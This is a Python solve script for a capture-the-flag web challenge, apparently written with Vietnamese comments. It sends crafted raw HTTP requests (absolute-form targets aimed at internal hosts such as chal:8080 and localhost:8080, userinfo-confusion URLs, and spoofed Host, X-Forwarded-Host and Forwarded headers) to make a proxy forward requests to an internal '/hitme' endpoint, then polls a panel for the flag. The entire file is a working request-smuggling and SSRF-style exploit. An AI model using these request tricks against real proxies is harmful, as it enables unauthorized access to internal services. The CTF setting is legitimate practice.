#!/usr/bin/env python3
import re
import socket
import sys
import time
from urllib.parse import urlsplit
from urllib.request import urlopen


def poll(panel_url):
    try:
        html = urlopen(panel_url.rstrip("/") + "/", timeout=5).read().decode(errors="replace")
    except Exception as e:
        print("[!] poll error:", repr(e))
        return False

    m = re.search(r"NHNC\{[^}]+\}", html)
    if m:
        print("[+] FLAG:", m.group(0))
        return True

    if "SSRF DETECTED" in html:
        print("[*] SSRF DETECTED, but no NHNC regex match")
    elif "WAITING" in html:
        print("[*] panel: WAITING")
    else:
        print("[*] panel unknown len:", len(html))
    return False


def raw(host, port, req):
    with socket.create_connection((host, port), timeout=6) as s:
        s.sendall(req.encode())
        data = b""
        while True:
            c = s.recv(4096)
            if not c:
                break
            data += c
    return data.decode(errors="replace")


def main():
    if len(sys.argv) != 2:
        print(f"Usage: {sys.argv[0]} PANEL_URL")
        print(f"Example: {sys.argv[0]} http://xxxx1.chal2.teagod.tech:8000/")
        sys.exit(1)

    panel = sys.argv[1].rstrip("/")
    u = urlsplit(panel)
    host = u.hostname
    port = u.port or 80

    external_hp = f"{host}:{port}"
    external_h = host

    print("[*] panel:", panel)
    print("[*] external hostport:", external_hp)

    if poll(panel):
        return

    reqs = []

    # Case quan trọng: proxy route bằng Host ngoài,
    # nhưng request-target absolute-form trỏ tới internal service.
    for internal in [
        "chal:8080",
        "chal-panel:8080",
        "localhost:8080",
        "127.0.0.1:8080",
    ]:
        for hh in [external_hp, external_h]:
            reqs.append((
                f"abs-internal target={internal}, Host={hh}",
                f"GET http://{internal}/hitme HTTP/1.1\r\n"
                f"Host: {hh}\r\n"
                f"User-Agent: solve\r\n"
                f"Connection: close\r\n\r\n"
            ))

    # Case cũ: route bằng absolute external, thử giữ Host nội bộ.
    for internal_host in [
        "chal:8080",
        "chal-panel:8080",
        "localhost:8080",
        "127.0.0.1:8080",
    ]:
        reqs.append((
            f"abs-external target, Host={internal_host}",
            f"GET http://{external_hp}/hitme HTTP/1.1\r\n"
            f"Host: {internal_host}\r\n"
            f"User-Agent: solve\r\n"
            f"Connection: close\r\n\r\n"
        ))

    # Userinfo confusion variants.
    for target in [
        f"{external_hp}@chal:8080",
        f"{external_h}@chal:8080",
        f"chal:8080@{external_hp}",
        f"chal-panel:8080@{external_hp}",
    ]:
        reqs.append((
            f"userinfo target={target}",
            f"GET http://{target}/hitme HTTP/1.1\r\n"
            f"Host: {external_hp}\r\n"
            f"User-Agent: solve\r\n"
            f"Connection: close\r\n\r\n"
        ))

    # Forwarded headers, phòng khi proxy/backend có middleware phụ.
    reqs.append((
        "origin external + forwarded internal",
        f"GET /hitme HTTP/1.1\r\n"
        f"Host: {external_hp}\r\n"
        f"X-Forwarded-Host: chal:8080\r\n"
        f"X-Host: chal:8080\r\n"
        f"Forwarded: host=chal:8080\r\n"
        f"User-Agent: solve\r\n"
        f"Connection: close\r\n\r\n"
    ))

    for i, (name, req) in enumerate(reqs, 1):
        print(f"\n[*] Try {i}/{len(reqs)}: {name}")
        print(req.replace("\r", "\\r").replace("\n", "\\n\n"))

        try:
            res = raw(host, port, req)
            print(res[:350])
        except Exception as e:
            print("[!] raw error:", repr(e))

        time.sleep(0.3)
        if poll(panel):
            return

    print("\n[-] Direct proxy tricks failed on this instance.")
    print("[!] Nếu vẫn WAITING, cần quay lại TV app nhưng không dùng /redirect tokenless nữa.")


if __name__ == "__main__":
    main()